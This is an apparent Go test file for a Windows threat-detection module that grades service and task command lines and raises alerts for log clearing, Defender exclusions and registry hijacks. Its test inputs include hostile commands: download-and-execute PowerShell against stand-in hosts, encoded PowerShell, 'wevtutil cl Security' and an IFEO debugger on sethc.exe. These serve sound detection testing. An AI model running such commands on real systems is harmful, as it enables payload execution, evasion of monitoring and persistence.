package runtime

import (
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
)

func windowsEvent(kind string, fields ...string) *core.SecurityEvent {
	e := core.NewSecurityEvent("collector", kind, core.SeverityInfo, "")
	e.Source, e.ObservationOnly = "collector:windows", true
	e.Details["reported_by"], e.Details["windows_event_id"], e.Details["host_id"] = "windows", "1", "PC1.example.test"
	for i := 0; i < len(fields); i += 2 {
		e.Details[fields[i]] = fields[i+1]
	}
	return e
}

// alertsFor gives the alerts of these events as "severity type".
func alertsFor(t *testing.T, events ...*core.SecurityEvent) (out []string) {
	t.Helper()
	cp := makeCapturingPipeline()
	w := startedModuleWithPipeline(t, cp)
	defer w.Stop()
	for _, e := range events {
		if err := w.HandleEvent(e); err != nil {
			t.Fatal(err)
		}
	}
	cp.mu.Lock()
	defer cp.mu.Unlock()
	for _, a := range cp.alerts {
		out = append(out, a.Severity.String()+" "+a.Type)
	}
	return out
}

func expectAlerts(t *testing.T, what string, got []string, want ...string) {
	t.Helper()
	if strings.Join(got, ", ") != strings.Join(want, ", ") {
		t.Errorf("%s: got %v, want %v", what, got, want)
	}
}

func TestGradeOfServicesAndTasks(t *testing.T) {
	const none = core.Severity(-1)
	for _, test := range []struct {
		service       bool
		name, command string
		want          core.Severity
	}{
		// Not ordinary.
		{true, "abcd", `%COMSPEC% /c echo abcd > \\.\pipe\abcd`, core.SeverityCritical},
		{true, "BTOBTO", `%COMSPEC% /Q /c echo dir ^> \\127.0.0.1\C$\__output 2^>^&1 > %TEMP%\run.bat`, core.SeverityHigh},
		{true, "u", `\\10.0.0.5\ADMIN$\u.exe`, core.SeverityHigh},
		{true, "u", `powershell.exe -File C:\Windows\Temp\u.ps1`, core.SeverityHigh},
		{true, "PSEXESVC", `%SystemRoot%\PSEXESVC.exe`, core.SeverityMedium},
		{true, "u", `C:\Windows\u8df.exe`, core.SeverityMedium},
		{true, "u", `cmd.exe /c start C:\tools\a.exe`, core.SeverityMedium},
		{true, "u", `C:\Users\anna\AppData\Roaming\u\a.exe`, core.SeverityMedium},
		{false, `\Updater`, `mshta.exe https://files.example.net/a`, core.SeverityHigh},
		{false, `\Updater`, `wscript.exe C:\Users\Public\a.vbs`, core.SeverityHigh},
		{false, `\Updater`, `powershell.exe -enc ZQBjAGgAbwAgADEA`, core.SeverityHigh},
		{false, `\Updater`, `C:\Users\anna\AppData\Local\Temp\a.exe`, core.SeverityMedium},
		{false, `\Updater`, `powershell -File C:\Users\anna\AppData\Roaming\x\a.ps1`, core.SeverityMedium},
		{false, `\Microsoft\Windows\Updater`, `C:\Users\Public\a.exe`, core.SeverityMedium},
		{false, `\Updater`, `C:\Windows\System32\..\Temp\a.exe`, core.SeverityMedium},
		{false, `\Updater`, `rundll32.exe C:\Users\anna\AppData\Roaming\a.dll,Run`, core.SeverityMedium},
		// Worth a note.
		{false, `\OneDrive Standalone Update Task-S-1-5-21`, `%localappdata%\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe`, core.SeverityLow},
		{false, `\ZoomUpdateTask`, `C:\Users\anna\AppData\Roaming\Zoom\bin\Zoom.exe --bg`, core.SeverityLow},
		{false, `\Backup`, `powershell.exe -NoProfile -File C:\Scripts\backup.ps1`, core.SeverityLow},
		{true, "Sysmon64", `C:\Windows\Sysmon64.exe`, core.SeverityLow},
		{true, "gitlab-runner", `C:\GitLab-Runner\gitlab-runner.exe run`, core.SeverityLow},
		{false, `\Short`, ``, core.SeverityLow},
		// Ordinary.
		{true, "edgeupdate", `"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /svc`, none},
		{true, "MozillaMaintenance", `"C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"`, none},
		{true, "GoogleUpdaterService", `"C:\Program Files (x86)\Google\GoogleUpdater\131.0\updater.exe" --system`, none},
		{true, "WinDefend", `"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.1\MsMpEng.exe"`, none},
		{true, "BITS", `C:\Windows\System32\svchost.exe -k netsvcs -p`, none},
		{true, "TrustedInstaller", `C:\Windows\servicing\TrustedInstaller.exe`, none},
		{true, "CcmExec", `C:\Windows\CCM\CcmExec.exe`, none},
		{true, "msiserver", `C:\Windows\System32\msiexec.exe /V`, none},
		{true, "VSStandardCollectorService150", `"C:\Program Files (x86)\Microsoft Visual Studio\Shared\Common\DiagnosticsHub.Collector\StandardCollector.Service.exe"`, none},
		{true, "VeeamAgent", `"C:\Program Files\Veeam\Endpoint Backup\Veeam.EndPoint.Service.exe"`, none},
		{false, `\Microsoft\Windows\WindowsUpdate\Scheduled Start`, `C:\Windows\system32\sc.exe start wuauserv`, none},
		{false, `\Microsoft\Office\Office Automatic Updates 2.0`, `C:\Program Files\Common Files\Microsoft Shared\ClickToRun\OfficeC2RClient.exe /update SCHEDULEDTASK`, none},
		{false, `\Microsoft\Windows\AppxDeploymentClient\x`, `%windir%\system32\rundll32.exe %windir%\system32\AppxDeploymentClient.dll,AppxPreStageCleanupRunTask`, none},
		{false, `\Microsoft\Windows\Defrag\ScheduledDefrag`, `%windir%\system32\defrag.exe -c -h -o`, none},
		{false, `\MicrosoftEdgeUpdateTaskMachineCore`, `C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe /c`, none},
		// An address as an argument, and a plain request.
		{false, "Report", `powershell.exe -NoProfile -File C:\Scripts\report.ps1 -Url "https://intranet.example/report?a=1&b=2"`, core.SeverityLow},
		{true, "Node", `"C:\Program Files\nodejs\node.exe" C:\app\server.js --url https://api.example`, core.SeverityMedium},
		{false, "Ping", `powershell.exe -Command "Invoke-WebRequest https://hc.example/ping -UseBasicParsing | Out-Null"`, core.SeverityLow},
		{false, "Place", `powershell.exe -File C:\Users\Public\report.ps1 -Url https://intranet.example/`, core.SeverityHigh},
		{false, "Saved", `powershell.exe -Command "Invoke-WebRequest https://hc.example/a -OutFile C:\a.exe"`, core.SeverityHigh},
		{false, "Run", `powershell.exe -Command "irm https://hc.example/a | iex"`, core.SeverityHigh},
		{false, "Block", `powershell.exe -Command "& ([scriptblock]::Create((iwr https://hc.example/a)))"`, core.SeverityHigh},
		{false, "Far script", `powershell.exe -File \\198.51.100.7\x\report.ps1 -Url https://intranet.example/`, core.SeverityHigh},
		{false, "No script", `node.exe -e "require('https').get('https://hc.example/a')" C:\app\server.js`, core.SeverityHigh},
		{false, "Second action", `powershell.exe -File C:\Scripts\report.ps1 && powershell.exe irm https://hc.example/a`, core.SeverityHigh},
	} {
		got, why := gradeWindowsStart(test.name, test.command, test.service)
		if why == "" {
			got = none
		}
		if got != test.want {
			t.Errorf("%s %q is %d (%s), want %d", test.name, test.command, got, why, test.want)
		}
	}
}

func TestErasedLogs(t *testing.T) {
	expectAlerts(t, "the Security log", alertsFor(t, windowsEvent("log_cleared", "log", "Security", "user", "anna")), "HIGH log_cleared")
	expectAlerts(t, "the Security log, saved first", alertsFor(t, windowsEvent("log_cleared", "log", "Security", "saved_first", "true")), "MEDIUM log_cleared")
	expectAlerts(t, "the log of a program", alertsFor(t, windowsEvent("log_cleared", "log", "MyApp")), "LOW log_cleared")
	var many []*core.SecurityEvent
	for i := range 40 {
		many = append(many, windowsEvent("log_cleared", "log", "MyApp"+strconv.Itoa(i)))
	}
	if got := alertsFor(t, many...); len(got) != 10 || got[9] != "HIGH log_cleared" {
		t.Errorf("forty logs give %v", got)
	}
}

func start(pid, name, line string) *core.SecurityEvent {
	return windowsEvent("process_start", "process_name", name, "pid", pid, "command_line", line)
}

func TestOneCauseRaisesOneAlert(t *testing.T) {
	command := start("5", "wevtutil.exe", "wevtutil cl Security")
	expectAlerts(t, "a command and the erased log", alertsFor(t, command, windowsEvent("log_cleared", "log", "Security")), "HIGH protection_disabled")
	expectAlerts(t, "another log", alertsFor(t, start("5", "wevtutil.exe", "wevtutil cl Setup"), windowsEvent("log_cleared", "log", "Security")), "HIGH protection_disabled", "HIGH log_cleared")
	other := windowsEvent("log_cleared", "log", "Security", "host_id", "PC2")
	expectAlerts(t, "another computer", alertsFor(t, command, other), "HIGH protection_disabled", "HIGH log_cleared")
	later := windowsEvent("log_cleared", "log", "Security")
	later.Timestamp = later.Timestamp.Add(time.Hour)
	expectAlerts(t, "an hour later", alertsFor(t, command, later), "HIGH protection_disabled", "HIGH log_cleared")

	poll := start("5", "wevtutil.exe", "wevtutil  cl Security")
	poll.Source, poll.Details["host_id"] = processMonitorSource, "pc1"
	delete(poll.Details, "reported_by")
	expectAlerts(t, "the same start from two sources", alertsFor(t, poll, command), "HIGH protection_disabled")

	first := windowsEvent("powershell_script", "script_rule", "protection_exclusion", "script_excerpt", `add-mppreference -exclusionpath d:\src`)
	expectAlerts(t, "a script and its effect", alertsFor(t, first, windowsEvent("protection_change", "change", "an exclusion was added", "setting", "paths", "value", `D:\src`, "product", "Microsoft Defender")), "MEDIUM protection_disabled")
	expectAlerts(t, "a more serious effect", alertsFor(t, first, windowsEvent("protection_change", "change", "an exclusion was added", "setting", "paths", "value", `D:\`, "product", "Microsoft Defender")),
		"MEDIUM protection_disabled", "HIGH protection_disabled")
}

func TestProtectionAndAccounts(t *testing.T) {
	defender := func(change, setting, value string) []string {
		return alertsFor(t, windowsEvent("protection_change", "change", change, "setting", setting, "value", value, "product", "Microsoft Defender"))
	}
	expectAlerts(t, "switched off", defender("real-time protection was switched off", "", ""), "HIGH protection_disabled")
	expectAlerts(t, "stopped", defender("a change was stopped by Tamper Protection", "", ""), "MEDIUM protection_disabled")
	for _, wide := range []string{`C:\`, `C:\Users`, `C:\Windows\Temp`, `%TEMP%`, `.exe`, `C:\Users\anna\Downloads`, `powershell.exe`} {
		expectAlerts(t, wide, defender("an exclusion was added", "x", wide), "HIGH protection_disabled")
	}
	for _, narrow := range []string{`D:\src`, `C:\Program Files\Microsoft SQL Server\MSSQL16\DATA`, `.mdf`, `devenv.exe`, `C:\Users\anna\source\repos`, `sqlservr.exe`} {
		expectAlerts(t, narrow, defender("an exclusion was added", "x", narrow), "MEDIUM protection_disabled")
	}
	expectAlerts(t, "less auditing", alertsFor(t, windowsEvent("audit_policy_change", "removed", "process starts")), "MEDIUM audit_policy_reduced")
	expectAlerts(t, "a weaker account", alertsFor(t, windowsEvent("account_change", "account", "svc", "action", "changed", "weakened", "no password is needed")), "MEDIUM account_weakened")
	for _, action := range []string{"enabled", "disabled", "deleted", "unlocked", "changed", "locked"} {
		expectAlerts(t, action, alertsFor(t, windowsEvent("account_change", "account", "anna", "action", action)))
	}
	var locked []*core.SecurityEvent
	for i := range 9 {
		locked = append(locked, windowsEvent("account_change", "account", "user"+strconv.Itoa(i), "action", "locked"))
	}
	expectAlerts(t, "many locked accounts", alertsFor(t, locked...), "MEDIUM accounts_locked")
}

func TestOtherWindowsRecords(t *testing.T) {
	share := windowsEvent("share_write", "path", `\\*\ADMIN$\a.exe`, "user", "anna")
	share.SourceIP = "10.0.0.5"
	expectAlerts(t, "a program on an administrator share, twice", alertsFor(t, share, share), "MEDIUM admin_share_program")
	expectAlerts(t, "another program for a helper", alertsFor(t, windowsEvent("registry_change", "path", `HKLM\x\Image File Execution Options\sethc.exe\Debugger`, "value", `C:\x.exe`, "lead", "another program starts in place of this one")), "HIGH registry_guarded")
	expectAlerts(t, "a debugger of a developer", alertsFor(t, windowsEvent("registry_change", "path", `HKLM\x\Image File Execution Options\myapp.exe\Debugger`, "value", `vsjitdebugger.exe`, "lead", "another program starts in place of this one")), "MEDIUM registry_guarded")
	expectAlerts(t, "an installed service", alertsFor(t, windowsEvent("registry_change", "path", `HKLM\System\CurrentControlSet\Services\a\Parameters\ServiceDll`, "value", `%SystemRoot%\System32\a.dll`, "lead", "the library of a service")))
	expectAlerts(t, "a lead of Sysmon", alertsFor(t, windowsEvent("sysmon_lead", "lead", "a program is hidden in a stream of a file", "path", `C:\a.txt:b.exe`)), "MEDIUM sysmon_lead")
	expectAlerts(t, "an unknown rule", alertsFor(t, windowsEvent("powershell_script", "script_rule", "no_such_rule")))
	expectAlerts(t, "a task without a command line", alertsFor(t, windowsEvent("scheduled_task", "name", `\x`, "com_handler", "{A}", "action", "created")))
}

func TestSecretsStayOutOfAlerts(t *testing.T) {
	cp := makeCapturingPipeline()
	w := startedModuleWithPipeline(t, cp)
	defer w.Stop()
	e := windowsEvent("windows_service", "name", "u", "command", `C:\tools\a.exe --password Wint3rSun`, "action", "created")
	core.HoldCommandLines(e)
	if err := w.HandleEvent(e); err != nil {
		t.Fatal(err)
	}
	cp.mu.Lock()
	defer cp.mu.Unlock()
	if len(cp.alerts) != 1 || strings.Contains(cp.alerts[0].Description, "Wint3rSun") || !strings.Contains(cp.alerts[0].Description, `a.exe`) {
		t.Fatalf("alerts %+v", cp.alerts)
	}
}
